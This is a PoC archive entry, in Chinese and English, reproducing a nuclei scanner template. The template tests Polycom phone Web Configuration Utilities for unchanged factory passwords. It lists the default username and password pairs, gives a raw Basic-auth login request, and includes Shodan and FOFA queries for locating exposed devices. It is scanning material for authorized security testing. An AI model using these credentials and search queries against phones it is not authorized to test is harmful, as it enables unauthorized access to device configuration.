---
title: 'polycom-default-login: Polycom Web Configuration Utility - Default Login'
cve: ''
severity: 高危
type: ''
vendor: polycom
product: uc_software
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/polycom/polycom-default-login.yaml
biupoc_url: https://poc.biu.life/ti/U7oiByKtlLt0OXNrbj2PuJgDcvUw5N6xosGAyJ2A85M9QVtJQH_9nEN2rZnzLpior9LQnm3YPHaSPgD5EA4LtK_2FC0VmQJwqqclcuponPoHjL3Wp1o
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/polycom/polycom-default-login.yaml
---

# polycom-default-login: Polycom Web Configuration Utility - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U7oiByKtlLt0OXNrbj2PuJgDcvUw5N6xosGAyJ2A85M9QVtJQH_9nEN2rZnzLpior9LQnm3YPHaSPgD5EA4LtK_2FC0VmQJwqqclcuponPoHjL3Wp1o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：uc_software
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

Polycom phone Web Configuration Utility accepts default credentials for administrator or user accounts when the factory passwords have not been changed. This template checks the authentication form for the login success response.

## PoC

```yaml
id: polycom-default-login

info:
  name: Polycom Web Configuration Utility - Default Login
  author: mr-pmillz
  severity: high
  description: |
    Polycom phone Web Configuration Utility accepts default credentials for administrator or user accounts when the factory passwords have not been changed. This template checks the authentication form for the login success response.
  impact: |
    An attacker can access phone configuration with the permissions of the compromised administrator or user account.
  remediation: |
    Change both administrator and user passwords, and restrict access to the Web Configuration Utility to trusted management hosts.
  reference:
    - https://support.ringcentral.com/article-v2/Default-Username-Password-Polycom-Phones.html
    - https://h30434.www3.hp.com/t5/Poly-Phones-Knowledge-Base/FAQ-What-is-the-warning-indication-triangle-exclamation-mark/ta-p/9510744
  classification:
    cwe-id: CWE-1392
  metadata:
    verified: true
    max-request: 5
    vendor: polycom
    product: uc_software
    shodan-query: http.html:"Polycom Web Configuration Utility"
    fofa-query: body="Polycom Web Configuration Utility"
  tags: default-login,polycom,voip

http:
  - raw:
      - |
        POST /form-submit/auth.htm HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    payloads:
      username:
        - Polycom
        - Admin
        - User
        - User
        - User
      password:
        - "456"
        - "456"
        - "123"
        - "789"
        - ""
    attack: pitchfork
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'lockparams|SUCCESS|0'

      - type: word
        part: content_type
        words:
          - 'text/plain'

      - type: word
        part: header
        words:
          - 'Polycom'
        case-insensitive: true

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a9b31b9becba58196bbf54fa67888aa3d0dca9d357e94a5816fb9f92ac213277022054577f4b417ba61b6932ad60c371ab22a71f737f5bfe6f3d8fb84020ad4ea9a4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_polycom-default-login-polycom-web-configuration-utility-default-login.yaml`](../../pocs/2026/2026_polycom-default-login-polycom-web-configuration-utility-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/polycom/polycom-default-login.yaml
